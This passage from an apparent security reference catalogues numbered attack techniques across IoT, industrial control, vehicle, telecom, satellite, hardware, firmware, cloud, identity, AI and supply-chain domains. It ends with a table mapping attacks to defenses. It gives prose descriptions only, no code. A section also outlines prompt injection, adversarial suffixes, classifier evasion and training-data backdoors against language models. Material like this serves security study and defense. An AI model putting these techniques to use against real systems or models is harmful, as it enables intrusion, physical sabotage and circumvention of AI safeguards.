153. **Universal Plug and Play (UPnP) WAN Traversal Abuse:** Exploiting UPnP to punch unsolicited holes through firewall NATs, exposing internal device web servers to the public internet.
154. **Embedded Web Server Buffer Overflows (Boa, GoAhead, mini_httpd):** Overwriting memory in lightweight embedded HTTP daemons via long `Authorization` or `Host` headers.
155. **Hardcoded Cryptographic Backdoors in IoT Firmware:** Cryptographic vendor keys baked into firmware distributions used across millions of mass-produced IoT devices.

### 5.3 Embedded Wireless Protocols (Zigbee, Z-Wave, BLE)
156. **Zigbee Network Key Sniffing:** Sniffing initial over-the-air key exchange during device pairing when the standard "ZigBeeAlliance09" default transport key is active.
157. **Z-Wave Replay & Downgrade Attacks:** Forcing Z-Wave smart locks to downgrade encryption from S2 (Security 2) to unencrypted S0 legacy mode.
158. **Bluetooth Low Energy (BLE) GATT Attribute Injection:** Sending unauthenticated read/write commands to exposed Generic Attribute Profile (GATT) services controlling smart locks, medical trackers, and home sensors.
159. **MQTT Unauthenticated Broker Injection:** Connecting to public MQTT brokers on port 1883 to publish malicious telemetry or issue unauthorized command topics (`home/alarm/disarm`).
160. **CoAP (Constrained Application Protocol) Amplification DDoS:** Exploiting UDP-based CoAP servers with high amplification factors (up to 34x) to flood victim targets.

---


# 6. DOMAIN 5: Operational Technology (OT), SCADA & Industrial Control Systems (ICS)

ICS/SCADA systems control physical reality: power generation, municipal water distribution, nuclear processing, oil refineries, and manufacturing lines. Security failures here cause kinetic damage and loss of life.

### 6.1 Industrial Protocol Exploitation (Lack of Authentication)
161. **Modbus TCP Function Code Injection:** Sending raw TCP packets on port 502 with Function Code 05 (Force Single Coil) or Function Code 15 (Force Multiple Coils) to open pipeline valves or trip breakers without authentication.
162. **DNP3 (Distributed Network Protocol 3) Unauthorized Control Operations:** Issuing DNP3 "Direct Operate" or "Select Before Operate" commands to remote terminal units (RTUs) to alter grid voltage regulators.
163. **Siemens S7 Protocol Command Injection:** Injecting unauthorized ISO-on-TCP (port 102) packets to force programmable logic controllers (PLCs) into `STOP` mode or overwrite DB data blocks.
164. **EtherNet/IP & CIP (Common Industrial Protocol) Exploitation:** Abusing CIP routing to inject unauthenticated control messages across industrial subnets.
165. **BACnet Building Automation Protocol Hijacking:** Manipulating BACnet/IP (port 47808) packets to disable physical access doors, override fire alarm systems, or alter commercial HVAC cooling setpoints.

### 6.2 Advanced Persistent Threat (APT) ICS Weaponry
166. **Stuxnet-Class Logic Replacement (PLC Man-in-the-Middle):** Intercepting Step7 engineering software sessions to inject malicious ladder logic into S7-300/400 PLCs while replaying benign telemetry back to human operators.
167. **TRITON / TRISIS Safety Instrumented System (SIS) Attack:** Weaponizing Schneider Electric Triconex safety systems via proprietary TriStation protocol injection to disable physical plant emergency shutdown tripwires.
168. **Industroyer / CrashOverride Substation Grid Attack:** Automated transmission of IEC 60870-5-104 and IEC 61850 control commands to trip electric transmission substation circuit breakers, causing regional blackouts.
169. **BlackEnergy 3 Word Macro Substation Disruption:** Utilizing malicious Office macros to drop KillDisk wiping malware across electrical distribution SCADA control workstations.
170. **PLC Rootkits & Firmware Tampering:** Overwriting real-time operating system (RTOS) firmware on PLCs to execute stealthy low-level pin manipulation independent of the supervisory ladder logic runtime.

### 6.3 HMI & Air-Gap Bypasses
171. **Human-Machine Interface (HMI) Screen Tampering:** Modifying SCADA HMI graphical rendering scripts to display normal operating temperatures to operators while actual machinery operates in critical failure states.
172. **Air-Gap Acoustic Exfiltration:** Modifying CPU/GPU fan speeds or coil whine frequencies in isolated SCADA networks to transmit exfiltrated data via ultrasonic acoustic waves to nearby compromised smartphones.
173. **Air-Gap Optical & LED Data Exfiltration:** Modifying hard drive activity LEDs or keyboard status LEDs to transmit binary Morse code to external camera optics.
174. **Stolen Engineering Workstation Dual-Homed Pivoting:** Exploiting maintenance laptops that bridge corporate IT networks and industrial OT demilitarized zones (OT-DMZ).

---


# 7. DOMAIN 6: Automotive, Avionics, Maritime & Transportation Technologies

Modern vehicles, commercial aircraft, and ocean vessels are complex cyber-physical networks of distributed Electronic Control Units (ECUs), avionics buses, and satellite navigation systems.

### 7.1 Automotive Cyber-Physical Attacks
175. **Controller Area Network (CAN) Bus Frame Injection:** Injecting raw CAN bus arbitration IDs over OBD-II or spliced physical wires to command steering actuators, apply physical brakes, or kill vehicle engines.
176. **CAN Bus Denial of Service (Bus-Off Attack):** Transmitting dominant zero-bits to force targeted vehicle ECUs into an error state ("Bus-Off"), disabling anti-lock braking systems (ABS) or airbag sensors.
177. **Remote Telematics Unit (TCU) Cellular Hijacking (Jeep Hack):** Exploiting open D-Bus communication ports on cellular-connected infotainment systems (Uconnect) to reflash V850 gateway chips and access the high-speed CAN bus.
178. **Keyless Entry Relay Attacks (Rolljam / RollBack):** Intercepting and replaying radio frequency rolling-code transmissions, or relaying keyfob proximity signals across hundreds of meters using RF transceivers.
179. **Tire Pressure Monitoring System (TPMS) RF Spoofing:** Transmitting forged 315/433 MHz RF frames with spoofed sensor IDs to trigger false instrument cluster alarms or track vehicle movements.
180. **Electric Vehicle (EV) Charging Station (EVSE) Hijacking:** Abusing the ISO 15118 protocol / Open Charge Point Protocol (OCPP) to compromise vehicle battery management systems (BMS) or grid distribution transformers.

### 7.2 Avionics & Aerospace Systems Attacks
181. **Automatic Dependent Surveillance-Broadcast (ADS-B) Spoofing:** Transmitting unauthenticated, unencrypted 1090 MHz Mode S RF signals with Software-Defined Radios (HackRF) to inject ghost aircraft onto air traffic control (ATC) radar scopes.
182. **Aircraft Communications Addressing and Reporting System (ACARS) Manipulation:** Intercepting and injecting VHF/satellite data link text messages carrying operational flight plans and weather clearances.
183. **In-Flight Entertainment (IFE) to Aircraft Control Domain Pivoting:** Exploiting vulnerabilities in passenger IFE Wi-Fi networks to bridge firewalls into the isolated Avionics Control Network (ARINC 429 / AFDX bus).
184. **Terrain Awareness and Warning System (TAWS) Signal Spoofing:** Feeding spoofed radio altimeter or GPS signals to trigger emergency terrain pull-up alerts inside aircraft cockpits.

### 7.3 Maritime Electronic Navigation Attacks
185. **Automatic Identification System (AIS) Vessel Ghosting:** Injecting fake VHF maritime transponder messages to display non-existent container ships or misrepresent hazardous cargo coordinates.
186. **Electronic Chart Display and Information System (ECDIS) Tampering:** Modifying digital nautical navigational charts via compromised USB update sticks to navigate vessels into shallow shoals or maritime hazards.
187. **Shipboard Dynamic Positioning (DP) Sensor Spoofing:** Feeding corrupted acoustic transponder data or spoofed GNSS coordinates to automated maritime vessel thruster positioning systems.

---


# 8. DOMAIN 7: Telecommunications, Cellular (2G/3G/4G/5G), RF & Wireless Networks

Telecommunications networks provide global critical voice, SMS, and data transport layers, governed by complex 3GPP and GSMA protocol standards.

### 8.1 Cellular Core & Radio Access Network (RAN) Attacks
188. **IMSI Catchers / False Base Stations (Stingrays):** Operating rogue GSM/LTE base stations that broadcast high signal power, forcing nearby mobile devices to downgrade encryption to unencrypted 2G GSM mode and harvest IMSI/IMEI identifiers.
189. **2G GSM Cipher Cracking (A5/1 & A5/2):** Decrypting recorded over-the-air GSM voice and SMS traffic in real time using precomputed rainbow tables (Kraken).
190. **SS7 (Signaling System No. 7) Global Location Tracking & SMS Interception:** Exploiting legacy routing trust in international SS7 signaling links (via leased Global Title addresses) to query Home Location Registers (HLR) for target cell tower coordinates and intercept two-factor SMS tokens.
191. **Diameter Protocol Exploitation (4G/LTE Core):** Injecting forged Diameter routing messages across international roaming exchanges (IPX) to perform subscriber denial of service or eavesdrop on LTE sessions.
192. **5G Rogue gNodeB Downgrade & Bidding Down Attacks:** Exploiting unprotected 5G Radio Resource Control (RRC) setup frames to force User Equipment (UE) to downgrade to insecure 4G or 3G protocols.
193. **5G Network Slicing Cross-Slice Isolation Compromise:** Exploiting misconfigured Service-Based Architecture (SBA) REST/JSON APIs within the 5G Service Communication Proxy (SCP) to leak traffic across isolated network slices.
194. **SIM Swapping Fraud:** Socially engineering mobile carrier retail staff to reassign a victim's phone number to an attacker-controlled SIM card, hijacking all associated SMS 2FA accounts.

### 8.2 Wi-Fi & Short-Range RF Exploitation
195. **WPA2 Key Reinstallation Attack (KRACK):** Forcing target Wi-Fi clients to reinstall an already-in-use cryptographic nonce during the 4-way handshake, resetting keystream state counters to zero and enabling traffic decryption.
196. **WPA3 Dragonblood Vulnerabilities:** Exploiting timing and cache side-channels in the Simultaneous Authentication of Equals (SAE) Dragonfly handshake to recover WPA3 passwords.
197. **Wi-Fi Deauthentication & Disassociation Flooding (802.11w Bypass):** Transmitting forged 802.11 management frames spoofing the Access Point's MAC address to disconnect connected clients and capture initial handshakes.
198. **Evil Twin / Rogue Captive Portal Attacks:** Establishing an unencrypted Wi-Fi access point with an identical SSID to a trusted network, tricking devices into connecting and harvesting credentials via rogue captive portals.
199. **Bluetooth BlueBorne Exploitation (CVE-2017-0781):** Exploiting remote memory corruption vulnerabilities in Bluetooth stack implementations (Android, Linux, Windows, iOS) without requiring device pairing.
200. **Bluetooth KNOB (Key Negotiation of Bluetooth) Attack:** Forcing Bluetooth devices during pairing to negotiate an encryption key entropy of down to a single byte (8 bits), which is immediately brute-forced.

### 8.3 Software-Defined Radio (SDR) & Satellite Navigation Attacks
201. **GPS / GNSS Spoofing & Time Synchronization Tampering:** Transmitting synthesized GPS signals with higher power than true orbital satellites to drift aircraft, maritime vessels, or financial stock exchange trading server clocks.
202. **GPS Meaconing:** Recording legitimate satellite signals and rebroadcasting them with a slight propagation delay to introduce spatial position errors.
203. **RFID & NFC Card Emulation and Relay:** Sniffing and relaying ISO 14443 contactless smart card communications across high-speed internet links to perform unauthorized physical door access or contactless payments.

---


# 9. DOMAIN 8: Satellite, Space Systems & Aerospace Ground Links

Satellite systems, satellite constellations (Starlink, Iridium, GPS), and space ground stations utilize specialized long-range radio frequency links and embedded space-grade microprocessors (SPARC, RAD750).

### 9.1 Satellite Uplink & Ground Segment Attacks
204. **Unauthorized Telecommand (TC) Uplink Injection:** Transmitting forged command packets on satellite uplink frequencies to adjust orbital attitude control thrusters, reorient solar panels away from the sun, or initiate de-orbit burns.
205. **Satellite Transponder Squatting & Unauthorized Piracy:** Uplinking high-power commercial signals to unused or bent-pipe satellite transponders to broadcast unauthorized television or data streams without leasing agreements.
206. **Ground Station Mission Operations Center (MOC) Breach:** Compromising ground segment enterprise servers and SCADA telemetry systems to commandeer satellite fleet management software.
207. **Satellite Uplink Jamming & Denial of Service:** Transmitting high-power continuous wave RF noise on satellite receiver frequencies to blind satellite transponders and silence downlinks.

### 9.2 Space-to-Ground Downlink & User Terminal Exploitation
208. **Unencrypted Satellite Downlink Eavesdropping:** Using consumer satellite dishes and DVB-S2 PC cards to passively intercept unencrypted consumer satellite internet traffic, corporate VSAT feeds, and military voice data.
209. **Satellite Constellation Telemetry Poisoning:** Transmitting corrupted ephemeris data to induce computational collision avoidance errors within automated space flight controllers.
210. **Satellite User Terminal Hardware Glitching (Starlink Dishy Modchip):** Using custom hardware interposers to perform voltage fault injection on the system-on-chip (SoC) of satellite user terminals, dumping secure bootloader keys.

---


# 10. DOMAIN 9: Hardware, Silicon, Microarchitecture & Physical Glitching

When software is mathematically proven secure, attackers violate the physical laws of the silicon chip itself. Hardware attacks operate at the transistor, trace, and atomic level.

### 10.1 Physical Fault Injection & Glitching
211. **Voltage Fault Injection (Voltage Glitching):** Dropping the CPU core supply voltage (`V_core`) for precisely timed nanosecond intervals during instruction execution to cause instruction skipping (e.g., bypassing `CMP; JNE` authentication gates).
212. **Clock Glitching:** Inserting transient overclocked pulses into the processor clock line to cause setup time violations in CPU flip-flops, corrupting register state.
213. **Electromagnetic Fault Injection (EMFI):** Discharging a localized high-voltage spark through a microscopic copper coil placed directly above the processor die, inducing eddy currents that flip arbitrary bits in CPU registers.
214. **Laser Fault Injection (LFI):** Shooting infrared laser pulses through the backside silicon substrate of decapsulated microchips to target individual memory cells or cryptographic state registers.

### 10.2 Side-Channel Cryptanalysis (Physical Emanations)
215. **Differential Power Analysis (DPA):** Measuring the microscopic power consumption variations of a cryptographic processor over thousands of AES/RSA operations to mathematically extract private keys.
216. **Electromagnetic Analysis (EMA):** Capturing electromagnetic radiation emissions radiating from CPU power inductors and bus lines using near-field probes to reconstruct processed cryptographic keys.
217. **Acoustic Cryptanalysis:** Using high-sensitivity parabolic microphones to record the ultrasonic acoustic noise (coil whine) emitted by power supply capacitors to extract RSA keys from laptop computers.
218. **Cold Boot Attacks on DRAM Remanence:** Freezing physical DRAM chips with cryogenic liquid spray (-50°C), physically removing the RAM sticks, and reading preserved memory contents on an external reader to extract BitLocker and TrueCrypt disk encryption keys.
219. **Chip-Off Memory Forensics:** Desoldering BGA (Ball Grid Array) NAND flash memory chips from locked devices and reading raw flash memory blocks directly via specialized hardware programmer sockets.

### 10.3 Microarchitectural CPU Attacks (Speculative Execution & Silicon Flaws)
220. **Spectre Variant 1 (Bounds Check Bypass - CVE-2017-5753):** Inducing speculative execution past array bounds to leak memory contents into CPU cache channels.
221. **Spectre Variant 2 (Branch Target Injection - CVE-2017-5715):** Poisoning indirect branch prediction units to cause speculative execution of arbitrary target gadgets.
222. **Meltdown (Rogue Data Cache Load - CVE-2017-5754):** Reading kernel memory from user-space through speculative execution before privilege checks complete.
223. **Downfall (Gather Data Sampling - CVE-2022-40982):** Leaking internal register states during execution of AVX vector `GATHER` instructions.
224. **Inception (AMD Transient Return - CVE-2023-20569):** Abusing branch sampling return instructions on AMD processors to leak arbitrary memory speculatively.
225. **Rowhammer DRAM Disturbance Attacks:** Rapidly reading adjacent memory rows in DRAM to induce electromagnetic crosstalk that flips bits in adjacent physical memory cells.
226. **Direct Memory Access (DMA) Attacks via PCIe & Thunderbolt:** Bypassing operating system access controls by reading and writing physical RAM directly via peripheral ports lacking IOMMU protections (PCILeech).
227. **Hertzbleed Side-Channel Attack:** Inferring cryptographic keys by measuring variations in CPU frequency scaling under dynamic power workloads.
228. **Hardware Trojans in Silicon Fabrication:** Modifying photolithographic semiconductor masks during chip manufacturing in overseas foundries to insert dormant, physically triggered backdoors.

---


# 11. DOMAIN 10: Firmware, BIOS/UEFI, Bootloaders & Hardware Root-of-Trust

Firmware executes before the operating system kernel boots, operating with ultimate system privileges. Firmware persistence survives hard drive wiping and OS reinstallation.

### 11.1 UEFI Bootkits & Pre-Boot Attacks
229. **UEFI Bootkit Injection into ESP (BlackLotus, CosmicStrand):** Deploying malicious EFI drivers into the EFI System Partition (ESP) to execute code before the operating system kernel initializes.
230. **Secure Boot Revocation List (DBX) Bypasses:** Booting operating systems using legitimately signed older Windows bootloaders that contain known memory corruption vulnerabilities.
231. **LogoFAIL Firmware Parser Exploitation (CVE-2023-5058):** Exploiting memory corruption vulnerabilities in image parsing engines embedded within UEFI firmware that process vendor logos during boot.
232. **Option ROM Expansion ROM Hijacking:** Injecting malicious firmware into the onboard flash ROM of PCIe expansion cards (network adapters, graphics cards) to compromise the system during early boot phases.
233. **Capsule Update Manipulation:** Bypassing authentication checks during UEFI capsule firmware flashing to flash modified, persistent rootkit firmware images.

### 11.2 Ring -1, Ring -2 & Hardware Root-of-Trust Exploits
234. **System Management Mode (SMM) Exploitation (Ring -2):** Hijacking execution within CPU System Management RAM (SMRAM) triggered via System Management Interrupts (SMIs), operating completely invisible to the hypervisor and kernel.
235. **Intel Management Engine (ME) JTAG & Execution Exploitation:** Exploiting buffer overflows in the ARC/x86 coprocessor running Minix firmware inside Intel chipsets, providing out-of-band remote root access.
236. **AMD Platform Security Processor (PSP) / Secure Processor Vulnerabilities:** Compromising the ARM Cortex-A5 micro-controller embedded within AMD processors that manages encryption keys and secure boot validation.
237. **Apple Secure Enclave Processor (SEP) Bootrom Exploitation:** Exploiting memory corruption in the bootrom of Apple's isolated security coprocessor to extract biometric fingerprint and facial template data.
238. **Trusted Platform Module (TPM) Bus Interception:** Sniffing cleartext BitLocker encryption keys transmitted across unencrypted SPI/LPC buses connecting the physical TPM chip to the CPU during boot.

---


# 12. DOMAIN 11: Virtualization, Hypervisors, Containers & Confidential Computing

Cloud providers rely on hardware-assisted virtualization (Intel VT-x, AMD-V) and operating system-level containerization (cgroups, namespaces) to enforce multi-tenant isolation.

### 12.1 Hypervisor Virtual Machine Escapes
239. **QEMU Virtual Device Heap Corruption (VENOM - CVE-2015-3456):** Exploiting buffer overflows in legacy virtual floppy disk controller code within QEMU to break out of guest VMs and execute arbitrary code on the host hypervisor.
240. **VMware ESXi OpenSLP Remote Code Execution (CVE-2021-21974):** Exploiting heap overflows in the OpenSLP service of bare-metal VMware ESXi hypervisors to deploy hypervisor-level ransomware.
241. **Hyper-V Synthetic Network / Video Controller Overflows:** Triggering memory corruption in Windows Hyper-V vSwitch or RemoteFX virtual GPU drivers to escape guest operating systems.
242. **KVM (Kernel-based Virtual Machine) Nested Virtualization Flaws:** Exploiting race conditions in hardware-assisted nested page tables (EPT/NPT) to gain host kernel access.

### 12.2 Container Breakouts & Kubernetes Exploits
243. **Docker Privileged Container Breakout (`--privileged`):** Accessing host block devices (`/dev/sda1`) or mounting the host root filesystem directly from inside an unrestricted container.
244. **Docker Socket Mount Compromise (`/var/run/docker.sock`):** Interacting with the exposed Docker daemon API inside a container to spawn a new root container on the host with the host root directory mounted.
245. **runC Container Runtime Escape (CVE-2019-5736):** Overwriting the host `runc` binary from inside a container by attaching to `/proc/self/exe`, gaining host root execution on subsequent container operations.
246. **Kubernetes Unauthenticated API Server Exploitation (Port 10250 / 6443):** Direct execution of commands inside pods or dumping secrets via misconfigured, unauthenticated kubelet or API server endpoints.
247. **Kubernetes Service Account Token Theft:** Exfiltrating automatically mounted service account tokens (`/var/run/secrets/kubernetes.io/serviceaccount/token`) to pivot laterally across the cluster.
248. **cgroup Release Agent Breakout:** Writing a custom script path to `/sys/fs/cgroup/release_agent` to execute arbitrary host commands when a container cgroup empties.

### 12.3 Confidential Computing & Enclave Exploits
249. **Intel SGX Enclave Memory Extraction (Foreshadow / L1TF - CVE-2018-3615):** Using speculative execution side-channels to read protected memory from inside Intel Software Guard Extensions (SGX) enclaves.
250. **SGAxe & CrossTalk Inter-Core Data Leaking:** Leaking data across distinct CPU cores from secure hardware enclaves using transient memory sampling.
251. **AMD SEV (Secure Encrypted Virtualization) Key Injection (SEV-SNP Bypasses):** Bypassing memory encryption protections in AMD EPYC processors by manipulating untrusted hypervisor page tables.

---


# 13. DOMAIN 12: Enterprise Identity, Active Directory & Hybrid Cloud IAM

Enterprise organizations authenticate employees and manage access via centralized directories, identity bridges, and cloud federations.

### 13.1 Active Directory & Kerberos Exploitation
252. **Kerberoasting Service Ticket Hash Cracking:** Requesting Kerberos TGS service tickets for accounts with configured Service Principal Names (SPNs) and cracking ticket hashes offline.
253. **AS-REP Roasting Pre-Authentication Disabled Accounts:** Harvesting encrypted Kerberos AS-REP responses for accounts that have "Do not require Kerberos preauthentication" enabled, cracking them offline.
254. **Pass-the-Hash (PtH) (T1550.002):** Authenticating to remote services using an NTLM password hash directly without needing the plaintext password.
255. **Pass-the-Ticket (PtT) (T1550.003):** Injecting stolen Kerberos Ticket Granting Tickets (TGT) directly into memory sessions to access domain services.
256. **Golden Ticket Permanent Domain Controller Compromise:** Forging valid Kerberos TGTs with arbitrary domain privileges using the cracked or stolen `KRBTGT` account hash.
257. **Silver Ticket Targeted Service Forgery:** Forging Kerberos TGS tickets for specific services using the compromised service account hash.
258. **DCSync Active Directory Replication Protocol Dumping:** Simulating Domain Controller replication traffic via the `MS-DRSR` protocol to dump active user hashes directly from Active Directory.
259. **LLMNR / NBT-NS Poisoning & NetNTLMv2 Capture (Responder):** Spoofing name resolution responses over local networks to capture authenticated NetNTLMv2 hashes.
260. **Coerced NTLM Authentication (PetitPotam, ShadowCoerce, PrinterBug):** Forcing remote servers to authenticate to an attacker listener via unauthenticated RPC protocols.

### 13.2 Active Directory Certificate Services (AD CS)
261. **AD CS ESC1 / ESC2 Subject Alternative Name (SAN) Forgery:** Requesting client authentication certificates using misconfigured certificate templates that permit subject alternative name (`SAN`) specification.
262. **AD CS ESC8 NTLM Relay to HTTP Enrollment Endpoints:** Relaying coerced NTLM authentication to AD CS HTTP enrollment endpoints to generate domain controller certificates.
263. **Kerberos Unconstrained Delegation TGT Extraction:** Extracting cached Kerberos TGTs from compromised machines configured with unconstrained delegation.

### 13.3 Cloud Identity & Federation Attacks (Azure AD / Okta / AWS IAM)
264. **Primary Refresh Token (PRT) Theft in Azure AD / Entra ID:** Extracting device-bound Primary Refresh Tokens from LSASS memory or TPM broker processes to bypass conditional access and MFA.
265. **Okta Cross-Tenant Session Impersonation:** Exploiting misconfigured federated identity provider trust to forge identity claims across organizational tenants.
266. **AWS STS AssumeRole Role-Chaining Exploits:** Traversal of complex cross-account IAM trust relationships to escalate privileges from a compromised dev role to administrative accounts.

---


# 14. DOMAIN 13: Cryptography, Key Exchange & Post-Quantum Threat Vectors

Cryptographic algorithms form the mathematical backbone of digital trust, data confidentiality, and software authenticity.

### 14.1 Classical Cryptographic Implementation Attacks
267. **Padding Oracle Attacks (CBC Mode) (CAPEC-463):** Decrypting and forging ciphertexts block-by-block by observing server padding validation error differentials.
268. **Bleichenbacher's RSA Padding Oracle Attack (ROBOT):** Exploiting error timing in PKCS#1 v1.5 RSA implementations to perform arbitrary decryption and signature forgery.
269. **Hash Length Extension Attacks:** Appending arbitrary data to unkeyed MD5, SHA-1, and SHA-256 hashes constructed via `hash(secret || message)`.
270. **Cryptographic Nonce Reuse in Stream Ciphers:** Reusing initialization vectors or nonces in stream ciphers (ChaCha20, AES-GCM) leading to complete keystream reconstruction and plaintext recovery.
271. **CurveBall / Windows CryptoAPI Spoofing (CVE-2020-0601):** Modifying the generator point in elliptic curve cryptography (ECC) root certificates to forge Microsoft digital signatures.
272. **Dual_EC_DRBG Kleptographic Backdoor:** Exploiting mathematical relationships between internal elliptic curve points in NSA-standardized random number generators to predict future encryption keys.

### 14.2 Post-Quantum & Quantum Threat Vectors
273. **Shor's Algorithm Quantum Factorization:** Using large-scale fault-tolerant quantum computers to solve prime factorization (RSA) and discrete logarithms (ECC/Diffie-Hellman) in polynomial time, rendering all public-key cryptography obsolete.
274. **Grover's Algorithm Quantum Search:** Using quantum superposition to search unstructured key spaces in $O(\sqrt{N})$ time, effectively halving the symmetric security strength of AES-128 to 64 bits.
275. **Harvest Now, Decrypt Later (HNDL):** Hostile nation-state adversaries systematically harvesting and archiving encrypted internet traffic today to decrypt it in the future when quantum hardware matures.
276. **Side-Channel Attacks on Post-Quantum Lattice Cryptography (Kyber/Dilithium):** Measuring power consumption and timing variations in implementations of NIST-selected lattice-based post-quantum cryptography to extract private keys.

---


# 15. DOMAIN 14: Artificial Intelligence, Machine Learning & Generative AI Systems

Artificial Intelligence models, Deep Neural Networks (DNNs), Large Language Models (LLMs), and autonomous agent frameworks present unprecedented adversarial attack surfaces.

### 15.1 Prompt Injection & Adversarial Jailbreaking
277. **Direct Prompt Injection (OWASP LLM01:2025):** Overriding system prompts and behavioral guardrails via crafted conversational inputs that trick the model into executing prohibited instructions.
278. **Indirect Prompt Injection:** Embedding hidden adversarial instructions in external data sources (websites, PDFs, emails, databases) ingested by autonomous AI agents during automated workflows.
279. **Adversarial Suffix Generation (GCG Attack):** Appending optimized token sequences (e.g., universal adversarial suffixes) that force language models to produce harmful responses by exploiting model gradients.
280. **Recursive Base64 & Multi-Language Evasion:** Obfuscating prompt payloads using multi-layered encodings, rare languages, or cipher substitutions that bypass safety classifiers.

### 15.2 Training Data, Weights & RAG Compromise
281. **Training Data Poisoning (OWASP LLM03:2025):** Compromising pre-training or fine-tuning datasets to introduce adversarial backdoors that trigger on specific target keywords.
282. **Model Inversion & Membership Inference Attacks:** Querying machine learning models to reconstruct private training data records (e.g., medical data, private source code, credit card numbers).
283. **Adversarial Image Perturbations (Computer Vision Evasion):** Adding imperceptible mathematical noise to images that forces neural networks to misclassify objects with high confidence (e.g., classifying a stop sign as a speed limit sign).
284. **Model Theft & Weight Extraction:** Reconstructing proprietary neural network architectures and weights by issuing systematic API queries and recording probability distributions.
285. **Retrieval-Augmented Generation (RAG) Vector Database Poisoning:** Injecting adversarial text fragments into retrieval pipelines to hijack semantic similarity matching and force biased model outputs.

### 15.3 Agentic Security & Tool Misuse
286. **Excessive Agency & Unvalidated Tool Execution (OWASP LLM08:2025):** Exploiting autonomous agents granted access to high-impact tools (shell execution, database operations, outbound email) to perform unauthorized real-world actions without human oversight.
287. **Insecure Output Handling leading to XSS/RCE (OWASP LLM02:2025):** Rendering raw LLM responses in client web browsers or passing them directly to system shells, leading to XSS, SQL injection, or command injection.

---


# 16. DOMAIN 15: Software Supply Chain, DevOps, CI/CD & Build Pipelines

Modern software development relies on thousands of interconnected third-party libraries, automated build environments, and digital code-signing processes.

### 16.1 Package Ecosystem Poisoning
288. **Dependency Confusion (CWE-1395):** Registering public packages on open-source registries (npm, PyPI, NuGet, crates.io) using internal private package names to force build systems to download public malicious substitutes.
289. **Typosquatting Package Attacks (CAPEC-632):** Publishing malicious libraries under package names that contain common typographical errors of popular open-source dependencies.
290. **Upstream Maintainer Account Compromise (XZ Utils - CVE-2024-3094):** Infiltrating open-source projects over years to introduce complex multi-stage backdoors into foundational utilities (e.g., `liblzma` compromising OpenSSH).
291. **Lockfile Poisoning & Checksum Stripping:** Modifying package integrity hashes within lockfiles (`package-lock.json`, `Pipfile.lock`) to pull altered dependencies during build steps.

### 16.2 Build Pipelines & Source Code Tampering
292. **CI/CD Pipeline Injection:** Manipulating automated build scripts (GitHub Actions workflows, Jenkinsfiles) to exfiltrate deployment credentials and secrets.
293. **Trojan Source Attacks (CVE-2021-42574):** Using Unicode Bidirectional (Bidi) control characters to alter how compilers interpret source code while keeping it visually normal to human reviewers.
294. **Compiler Backdooring (Ken Thompson Hack - Reflections on Trusting Trust):** Backdooring a compiler so that it automatically injects backdoors into compiled code and subsequent compiler rebuilds without source-level artifacts.
295. **Stolen Private Code-Signing Certificate Abuse:** Signing malware with stolen private developer certificates to bypass operating system security verification controls.
296. **SolarWinds-Class Build System Tampering (SUNBURST):** Compromising software build servers to inject malicious source files into memory during active compilation cycles without altering files on disk.

---


# 17. DOMAIN 16: Human Engineering, Physical Infiltration & Hardware Drops

The human operator and physical facility boundaries represent foundational attack surfaces capable of bypassing mathematical encryption and digital perimeters.

### 17.1 Social Engineering & Deceptive Interactions
297. **Spear Phishing with Weaponized Office / PDF Documents:** Crafting targeted emails containing malicious attachments exploiting zero-day parser flaws or macro-enabled droppers.
298. **Deepfake Voice & Video Impersonation (CEO Fraud):** Synthesizing executive voices using AI voice-cloning software to instruct accounting personnel to execute fraudulent multi-million dollar wire transfers.
299. **Voice Phishing (Vishing) & Helpdesk Credential Interception:** Calling corporate IT service desks impersonating employees to request password resets or bypass MFA registration controls.
300. **SMS Phishing (Smishing) with Reverse Proxy Links:** Delivering deceptive SMS alerts linking to mobile-optimized phishing proxies harvesting banking credentials.

### 17.2 Physical Hardware Drops & Facility Infiltration
301. **Keystroke Injection via Malicious USB (Rubber Ducky / BadUSB):** Reprogramming USB microcontroller firmware to emulate human HID keyboards, executing hundreds of command-line keystrokes within seconds upon insertion.
302. **Hardware Network Implants (LAN Turtle / Packet Squirrel):** Dropping covert Ethernet hardware interposers between workstations and corporate wall jacks to establish cellular out-of-band remote VPN tunnels.
303. **Physical Access RFID Badge Cloning:** Using handheld high-frequency RFID cloners (Proxmark3, Flipper Zero) to read employee door access cards and write clones onto blank smart cards.
304. **Physical Lock Bypassing & Elevator Controls Override:** Utilizing lockpicking, tubular lock picks, bump keys, or elevator fire service keys to gain unrestricted physical access to server rooms.

---


# 18. UNIVERSAL MASTER MATRIX: Cross-Domain Attack & Defense Mapping

The following matrix connects the world's most critical cyber attack classes across their operating domain, standard MITRE IDs, and universal defense architectures:

| Universal Attack Class | Primary Domain | MITRE Framework ID | CWE Equivalent | Universal Defense & Mitigation |
| :--- | :--- | :--- | :--- | :--- |
| **SQL Injection** | Web & Cloud | CAPEC-66 / T1190 | CWE-89 | Strict Prepared Statements / Parameterized Queries |
| **Command Injection** | Web & Desktop | CAPEC-88 / T1059 | CWE-78 | Input Whitelisting / Avoiding System Shells |
| **Cross-Site Scripting (XSS)** | Web & Mobile | CAPEC-63 / T1189 | CWE-79 | Context-Aware Output Encoding / Strict CSP |
| **Stack Buffer Overflow** | Desktop & Kernel | CAPEC-100 / T1203 | CWE-121 | Stack Canaries / Memory-Safe Languages (Rust) |
| **Heap Buffer Overflow** | Desktop & Embedded | CAPEC-92 / T1203 | CWE-122 | Hardened Allocators / ASLR / Bounds Checking |
| **Use-After-Free (UAF)** | Desktop & Browser | CAPEC-684 / T1203 | CWE-416 | Smart Pointers / Garbage Collection / Safe-Linking |
| **Process Hollowing** | Desktop Operating Systems | CAPEC-640 / T1055.012 | CWE-119 | EDR Behavioral Telemetry / Memory Scanning |
| **DLL Side-Loading** | Desktop Operating Systems | CAPEC-471 / T1574.002 | CWE-427 | Strict Path Loading / Digital Signature Checking |
| **Server-Side Request Forgery** | Web & Cloud | CAPEC-664 / T1190 | CWE-918 | IMDSv2 Enforce / Internal Network Firewalls |
| **HTTP Request Smuggling** | Web Infrastructure | CAPEC-273 / T1190 | CWE-444 | End-to-End HTTP/2 or Strict RFC Parsing |
| **Padding Oracle** | Cryptographic Engines | CAPEC-463 / T1557 | CWE-327 | Authenticated Encryption (AES-GCM / ChaCha20-Poly1305) |
| **Spectre / Meltdown** | CPU Silicon | CAPEC-610 / T1203 | CWE-125 | Microcode Updates / KPTI / Retpoline |
| **Rowhammer Bit-Flipping** | DRAM Hardware | CAPEC-Hardware | CWE-Hardware | Target Row Refresh (TRR) / ECC Memory |
| **UEFI Bootkit (BlackLotus)** | Firmware & BIOS | T1542.001 | CWE-119 | Secure Boot DBX Updates / Hardware TPM 2.0 |
